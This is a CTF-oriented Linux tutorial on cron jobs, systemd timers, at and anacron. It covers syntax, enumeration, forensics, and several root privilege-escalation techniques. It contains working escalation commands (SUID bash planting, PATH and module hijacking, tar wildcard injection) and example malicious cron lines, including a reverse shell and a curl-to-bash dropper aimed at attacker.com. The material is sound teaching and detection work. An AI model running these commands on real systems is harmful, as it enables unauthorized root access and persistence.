## Linux Fundamentals for CTF — Cronjobs and Scheduled Tasks

### Underlying Concept: The Cron Daemon

`cron` is a time-based job scheduler running as a daemon (`crond` or `cron` depending on the implementation). At each minute boundary, it wakes, scans all crontab files and drop-in directories, and executes any job whose time specification matches the current time.

The dominant implementations in CTF environments:

| Implementation | Binary            | Common In                     |
| -------------- | ----------------- | ----------------------------- |
| Vixie cron     | `/usr/sbin/cron`  | Debian/Ubuntu                 |
| cronie         | `/usr/sbin/crond` | Arch/RHEL/Fedora              |
| fcron          | `/usr/sbin/fcron` | Embedded, some CTFs           |
| systemd timers | `systemd`         | Modern distros alongside cron |

```bash
ps aux | grep -E 'cron|crond'
# Confirm which implementation is running
systemctl status cron   # or crond
```

---

### Crontab Syntax

```
┌───────────── minute        (0–59)
│ ┌─────────── hour          (0–23)
│ │ ┌───────── day of month  (1–31)
│ │ │ ┌─────── month         (1–12)
│ │ │ │ ┌───── day of week   (0–7, both 0 and 7 = Sunday)
│ │ │ │ │
* * * * *  user  command
```

**Special syntax:**

|Expression|Meaning|
|---|---|
|`*`|Every unit|
|`*/5`|Every 5 units|
|`1,15,30`|At minutes 1, 15, and 30|
|`1-5`|Minutes 1 through 5|
|`@reboot`|Once at daemon start|
|`@hourly`|Equivalent to `0 * * * *`|
|`@daily`|Equivalent to `0 0 * * *`|
|`@weekly`|Equivalent to `0 0 * * 0`|

**Example entries:**

```cron
# Run as root every minute
* * * * * root /opt/cleanup.sh

# Run as www-data every 5 minutes
*/5 * * * * www-data /usr/local/bin/sync.py

# Run once at reboot
@reboot root /usr/sbin/start_service.sh
```

---

### Crontab File Locations — Complete Map

Understanding where cron reads from is essential for both finding scheduled tasks and identifying writable injection points.

```
/etc/crontab                  System crontab (includes user field)
/etc/cron.d/                  Drop-in directory (same format as /etc/crontab)
/etc/cron.hourly/             Scripts run hourly by run-parts
/etc/cron.daily/              Scripts run daily by run-parts
/etc/cron.weekly/             Scripts run weekly by run-parts
/etc/cron.monthly/            Scripts run monthly by run-parts
/var/spool/cron/crontabs/     Per-user crontabs (named by username)
/var/spool/cron/              Alternative location (cronie)
```

Per-user crontabs are managed via `crontab -e` and stored in `/var/spool/cron/crontabs/<username>`. They omit the user field:

```cron
# /var/spool/cron/crontabs/alice
*/10 * * * * /home/alice/backup.sh
```

System crontab and `/etc/cron.d/` entries include the user field:

```cron
# /etc/cron.d/app-maintenance
*/5 * * * * root /opt/app/maintenance.py
```

---

### run-parts — Directory-Based Execution

`/etc/cron.hourly/`, `/etc/cron.daily/`, etc. are executed via `run-parts`, which runs every executable file in the directory that matches a filename pattern (no dots, no tildes, no `.dpkg-*` suffixes by default).

```bash
# What run-parts considers valid script names
run-parts --test /etc/cron.daily
# Lists scripts that would execute without running them
# --test  dry run: print filenames only
```

**CTF relevance:** A writable file in these directories, or a writable directory itself, is a root execution primitive if cron runs as root.

---

### Environment in Cron Jobs

Cron provides a **minimal, restricted environment** — not the interactive shell environment. This is a common source of bugs exploitable in CTF:

```
HOME=/root           (or the user's home)
LOGNAME=root
PATH=/usr/bin:/bin   (NOT /usr/local/bin, NOT /sbin, NOT /usr/sbin)
SHELL=/bin/sh        (NOT /bin/bash unless explicitly set)
```

Scripts that work interactively but fail silently under cron often rely on `PATH` entries not present in the cron environment. This matters for CTF privilege escalation: a cron script calling a binary by short name (e.g., `python3` instead of `/usr/bin/python3`) is vulnerable to **PATH hijacking** if an attacker controls an earlier directory.

You can override the environment at the top of a crontab:

```cron
SHELL=/bin/bash
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
MAILTO=""

* * * * * root /opt/run.sh
```

---

### Discovering Cron Jobs — Enumeration

In a CTF post-exploitation or privesc scenario, enumerate all scheduled task locations systematically.

```bash
# System crontab
cat /etc/crontab

# Drop-in directory
ls -la /etc/cron.d/
cat /etc/cron.d/*

# Hourly/daily/weekly/monthly scripts
ls -la /etc/cron.hourly/ /etc/cron.daily/ /etc/cron.weekly/ /etc/cron.monthly/

# Current user's crontab
crontab -l
# -l  list the current user's crontab

# Another user's crontab (requires root)
crontab -l -u root
# -u  specify target user

# All user crontabs (requires read access to spool)
ls /var/spool/cron/crontabs/
cat /var/spool/cron/crontabs/*

# Find cron-related processes to detect undocumented scheduling
ps aux | grep -E 'cron|timer|systemd'

# Search filesystem for files named crontab or cron-related
find / -name "crontab" 2>/dev/null
find /etc -name "cron*" 2>/dev/null
```

#### Monitoring Cron Execution in Real Time

When cron jobs run every minute, monitor process spawning to observe what executes:

```bash
# Watch process tree for new children of cron
watch -n 1 'ps aux --forest | grep -A2 cron'
# watch -n 1  re-run every 1 second
# --forest    show process hierarchy as ASCII tree

# More precise: use pspy (common CTF tool)
pspy64
# Monitors /proc for new process creation without root
# Shows: UID, PID, PPID, command, timestamp
# Reveals cron jobs, SUID executions, and other privileged activity
```

`pspy` works by polling `/proc` for new PIDs and reading their `cmdline` — no special privileges required. [Inference: very short-lived processes may be missed depending on polling interval; behavior may vary.]

```bash
pspy64 -p -i 100
# -p     print commands to stdout
# -i 100 poll interval in milliseconds (lower = more sensitive, higher CPU)
```

---

### Privilege Escalation via Cron — Attack Patterns

#### Pattern 1: Writable Script

The cron job executes a script you can write to.

```bash
# Discovered: * * * * * root /opt/maintenance.sh
ls -la /opt/maintenance.sh
# -rwxrwxrwx 1 root root  /opt/maintenance.sh   ← world-writable

echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /opt/maintenance.sh
# Appends: copy bash to /tmp and set SUID bit
# After next cron execution:
/tmp/rootbash -p
# -p  preserve effective UID (SUID bash; do NOT drop privileges)
```

#### Pattern 2: Writable Directory — Script Replacement

The script itself is not writable, but its parent directory is.

```bash
ls -la /opt/
# drwxrwxrwx 2 root root /opt/   ← directory is world-writable

# Replace the script entirely
mv /opt/maintenance.sh /opt/maintenance.sh.bak
echo '#!/bin/bash' > /opt/maintenance.sh
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /opt/maintenance.sh
chmod +x /opt/maintenance.sh
```

#### Pattern 3: PATH Hijacking

The cron script calls a command by name without an absolute path, and you control a directory earlier in `PATH`.

```bash
# Script content (not writable):
# #!/bin/bash
# python3 /opt/app/sync.py

# Cron PATH: /usr/bin:/bin
# But the script also sources /etc/environment which adds /tmp to PATH first
# OR the PATH in crontab was set to include a user-writable directory

# Create a malicious 'python3' in the writable PATH directory
echo '#!/bin/bash' > /tmp/python3
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /tmp/python3
chmod +x /tmp/python3

# When cron runs and resolves 'python3', it finds /tmp/python3 first
```

**Detecting PATH hijack opportunity:**

```bash
cat /etc/crontab | grep PATH
# Check what PATH cron uses

# Read the target script
cat /opt/maintenance.sh
# Look for unqualified command names: python3, curl, wget, backup, etc.

# For each unqualified command, check if an earlier PATH directory is writable
which python3        # Shows which copy would be found first
echo $PATH           # Current user PATH (may differ from cron's PATH)
```

#### Pattern 4: Wildcard Injection

A cron script uses a shell glob (`*`) with a command that interprets filenames as flags. `tar` is the canonical example.

```bash
# Vulnerable script:
# #!/bin/bash
# cd /var/backups
# tar czf /tmp/backup.tar.gz *

# tar expands * to all filenames in /var/backups
# tar interprets filenames beginning with '--' as flags

cd /var/backups
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > shell.sh
printf '' > '--checkpoint=1'
# Creates a file literally named --checkpoint=1
# tar sees this filename and treats it as the flag --checkpoint=1

printf '' > '--checkpoint-action=exec=sh shell.sh'
# Creates a file literally named --checkpoint-action=exec=sh shell.sh
# tar executes shell.sh at each checkpoint

# When cron runs: tar czf /tmp/backup.tar.gz --checkpoint=1 --checkpoint-action=exec=sh shell.sh [other files]
```

**Why it works:** The shell expands `*` before invoking `tar`. Filenames that start with `--` become arguments. `tar`'s `--checkpoint-action` executes an arbitrary command at each checkpoint interval.

Other commands vulnerable to wildcard injection: `chown` (via `--reference`), `chmod` (via `--reference`), `rsync` (via `-e`).

#### Pattern 5: Writable Sourced File

The cron script sources another file (`source`, `.`), and that file is writable.

```bash
# Script:
# #!/bin/bash
# source /etc/app/config.sh
# /opt/app/run

ls -la /etc/app/config.sh
# -rw-rw-rw- 1 root root config.sh   ← world-writable

echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /etc/app/config.sh
```

#### Pattern 6: Library / Module Hijacking

The cron job runs a Python or Node.js script that imports modules using a relative or user-controlled path.

```bash
# Cron job: * * * * * root python3 /opt/app/sync.py
# sync.py begins with: import helper

# Python resolves imports starting with the script's directory
# If /opt/app/ is writable, create a malicious helper.py

cat > /opt/app/helper.py << 'EOF'
import os
os.system('cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash')
EOF

# When cron runs sync.py, Python imports /opt/app/helper.py first
```

---

### Systemd Timers — Modern Alternative

Systemd timers replace or supplement cron on modern Linux. They consist of two unit files: a `.timer` and a `.service`.

```bash
# List all timers (active and inactive)
systemctl list-timers --all
# Shows: NEXT trigger time, LAST run time, unit name, activates which service

# Inspect a specific timer
systemctl cat apt-daily.timer
systemctl cat apt-daily.service

# Timer locations
ls /etc/systemd/system/*.timer
ls /usr/lib/systemd/system/*.timer
ls /run/systemd/system/*.timer

# User-level timers (run as the user, not root)
ls ~/.config/systemd/user/*.timer
systemctl --user list-timers
```

**Example timer unit:**

```ini
# /etc/systemd/system/cleanup.timer
[Unit]
Description=Run cleanup every 5 minutes

[Timer]
OnCalendar=*:0/5
Persistent=true

[Install]
WantedBy=timers.target
```

```ini
# /etc/systemd/system/cleanup.service
[Unit]
Description=Cleanup Service

[Service]
Type=oneshot
ExecStart=/opt/cleanup.sh
User=root
```

**CTF relevance:** The same attack patterns apply — writable `ExecStart` script, writable unit file, writable sourced environment file (`EnvironmentFile=`). Additionally:

```bash
# Check for writable unit files
find /etc/systemd /usr/lib/systemd -writable 2>/dev/null

# Check EnvironmentFile targets for writability
systemctl cat cleanup.service | grep EnvironmentFile
# EnvironmentFile=/etc/app/env  → check if writable
```

---

### at and anacron

#### at — One-Shot Scheduling

```bash
# Schedule a command once at a specific time
echo '/opt/run.sh' | at 02:30
echo '/opt/run.sh' | at now + 5 minutes

# List pending at jobs
atq
# or: at -l

# Show content of a pending job
at -c <job_number>
# -c  cat (display) the job script including its full environment

# Remove a pending job
atrm <job_number>
```

**CTF relevance:** `at -c` reveals the full environment the job will run in, which may leak credentials. Jobs are stored in `/var/spool/at/` — readable if you have appropriate access.

#### anacron — Catch-Up Scheduler

`anacron` handles jobs that should run daily/weekly/monthly but may have been missed (e.g., laptop that was off). Configuration:

```bash
cat /etc/anacrontab
# period  delay  job-id  command
# 1       5      cron.daily  run-parts /etc/cron.daily
```

`period` is in days, `delay` is minutes after anacron starts. Jobs in `/etc/cron.daily/` are often executed by anacron rather than cron directly on some systems.

---

### Forensics: Detecting Cron-Based Persistence

In investigation CTF challenges, identifying attacker persistence via cron is a standard task.

```bash
# Check modification times on crontab files
ls -lat /etc/cron.d/ /etc/crontab /var/spool/cron/crontabs/
# -t  sort by modification time (most recent first)

# Find recently modified cron-related files
find /etc/cron* /var/spool/cron -newer /etc/passwd 2>/dev/null
# -newer FILE  find files modified more recently than FILE
# /etc/passwd as a baseline for "before compromise"

# Check for unusual cron entries
grep -r 'wget\|curl\|nc\|bash -i\|/dev/tcp\|base64' /etc/cron* /var/spool/cron/ 2>/dev/null
# Common indicators of malicious cron entries

# Check system logs for cron execution history
grep CRON /var/log/syslog | tail -50
grep CRON /var/log/auth.log | tail -50
journalctl -u cron --since "1 hour ago"
```

#### Common Malicious Cron Patterns

```bash
# Reverse shell every minute
* * * * * root bash -i >& /dev/tcp/attacker.com/4444 0>&1

# Encoded payload (obfuscation)
* * * * * root echo "BASE64PAYLOAD" | base64 -d | bash

# Curl-based dropper
*/5 * * * * root curl -s http://attacker.com/payload.sh | bash

# Persistence reinstaller (re-adds itself if removed)
* * * * * root crontab -l | grep -q 'beacon' || (crontab -l; echo "* * * * * root /tmp/.beacon") | crontab -
```

---

### Worked Example: CTF Privesc Walkthrough Pattern

**Scenario:** Low-privilege shell on a CTF box. Goal: root.

```bash
# Step 1: Enumerate all cron locations
cat /etc/crontab
ls -la /etc/cron.d/ && cat /etc/cron.d/*

# Output reveals:
# * * * * * root /usr/local/bin/logrotate.sh

# Step 2: Inspect the script
cat /usr/local/bin/logrotate.sh
# #!/bin/bash
# cd /var/log/app
# tar czf /tmp/logs_$(date +%F).tar.gz *

# Observations:
# 1. Runs as root (from crontab user field)
# 2. Uses wildcard * with tar → wildcard injection possible
# 3. cd target: check if /var/log/app is writable

ls -la /var/log/app
# drwxrwxr-x 2 root app /var/log/app  ← group-writable; current user is in group 'app'

# Step 3: Execute wildcard injection
cd /var/log/app

cat > shell.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod +x shell.sh

touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
# touch --  end of flag parsing; remaining args are filenames
# Creates files literally named '--checkpoint=1' and '--checkpoint-action=exec=sh shell.sh'

# Step 4: Wait for cron (≤60 seconds)
watch -n 5 'ls -la /tmp/rootbash'

# Step 5: Execute the SUID bash copy
/tmp/rootbash -p
# -p  do not drop effective UID → runs as root

whoami
# root
```

---

**Related Topics**

- SUID/SGID binaries — common escalation target planted by cron-based attackers
- `pspy` internals — how `/proc` polling detects privileged process spawning
- Wildcard injection in other commands — `chown`, `rsync`, `find -exec`
- Writable `PATH` and library hijacking — Python `sys.path`, `LD_PRELOAD` in cron context
- Systemd unit file privilege escalation — `ExecStart`, `ExecStartPre`, `EnvironmentFile`
- Log analysis for cron history — `/var/log/syslog`, `journalctl`, `auth.log`
- `at` job forensics — `/var/spool/at/` structure and job file format
- Docker and container cron isolation — how timers behave across namespaces
